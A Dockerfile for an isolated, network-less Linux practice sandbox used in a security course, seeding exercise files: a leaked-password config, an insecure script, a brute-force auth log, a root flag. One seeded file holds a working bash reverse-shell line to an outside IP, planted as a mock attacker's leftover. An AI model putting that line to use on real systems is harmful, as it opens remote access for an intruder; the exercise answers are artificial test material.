# Session 2 practice sandbox - a real, isolated Linux shell students can run
# commands in. Built once (needs network to fetch packages); the resulting
# image runs with --network none at all times, so nothing baked in here is
# reachable once a student's container is actually running.
FROM debian:bookworm-slim

RUN apt-get update && apt-get install -y --no-install-recommends \
      bash coreutils grep sed gawk findutils tar less nano tree \
      procps net-tools openssh-client sudo \
    && rm -rf /var/lib/apt/lists/*

# A real, unprivileged user - sudo/su are still practicable because the
# container itself (not this account) is what's actually confined: no
# capabilities, no network, capped memory/cpu/process-count, and destroyed
# at the end of every session. Root *inside* this box is not root anywhere
# else.
RUN useradd -m -s /bin/bash student \
    && echo 'student ALL=(ALL) NOPASSWD:ALL' > /etc/sudoers.d/student \
    && chmod 440 /etc/sudoers.d/student

# Pentest/blue-team-flavored scenario files (server/src/routes/sandbox.ts's
# TASKS reference these directly) - a leaked-credential config, a
# world-writable script that needs hardening, a brute-force auth log, and a
# hidden file left behind by a mock "attacker." SUID-hunting and privilege
# escalation tasks deliberately need no extra seeding here - /usr/bin/sudo
# et al. are real SUID-root binaries on a stock Debian image already, and
# /root/flag.txt below is the only thing that has to be created as root.
RUN mkdir -p /home/student/practice/logs /home/student/practice/scripts /home/student/practice/configs /home/student/practice/tempdir \
    && printf 'app_name=InternalPortal\ndebug=false\ndb_host=127.0.0.1\ndb_user=admin\ndb_password=SuperSecret123!\nlog_level=info\n' \
       > /home/student/practice/configs/webapp.conf \
    && printf '#!/bin/bash\n# takes a backup of the internal portal database\necho "backing up..."\n' \
       > /home/student/practice/scripts/backup.sh \
    && chmod 666 /home/student/practice/scripts/backup.sh \
    && printf '#!/bin/bash\n# shared team utility - everyone on the team should be able to run it\necho "shared tool executed"\n' \
       > /home/student/practice/scripts/shared-tool.sh \
    && chmod 644 /home/student/practice/scripts/shared-tool.sh \
    && printf 'Jan 10 09:58:01 sandbox sshd[1021]: Accepted password for student from 192.168.1.50 port 51022 ssh2\nJan 10 10:02:15 sandbox sshd[1022]: Failed password for root from 45.33.12.9 port 41210 ssh2\nJan 10 10:02:17 sandbox sshd[1023]: Failed password for root from 45.33.12.9 port 41214 ssh2\nJan 10 10:02:20 sandbox sshd[1024]: Failed password for admin from 45.33.12.9 port 41220 ssh2\nJan 10 10:02:24 sandbox sshd[1025]: Failed password for root from 45.33.12.9 port 41230 ssh2\nJan 10 10:05:00 sandbox sshd[1026]: Accepted password for admin from 192.168.1.51 port 51100 ssh2\n' \
       > /home/student/practice/logs/auth.log \
    && printf '#!/bin/bash\n# reverse shell - do not remove\nbash -i >& /dev/tcp/45.33.12.9/4444 0>&1\n' \
       > /tmp/.backdoor.sh \
    && echo 'FLAG{privilege_escalation_confirmed}' > /root/flag.txt \
    && chmod 600 /root/flag.txt \
    && echo 'marker: this file only shows up with ls -la' > /home/student/.secret_note \
    && echo 'temporary scratch file - safe to delete' > /home/student/practice/tempdir/junk.txt \
    && chown -R student:student /home/student

USER student
WORKDIR /home/student
CMD ["/bin/bash"]
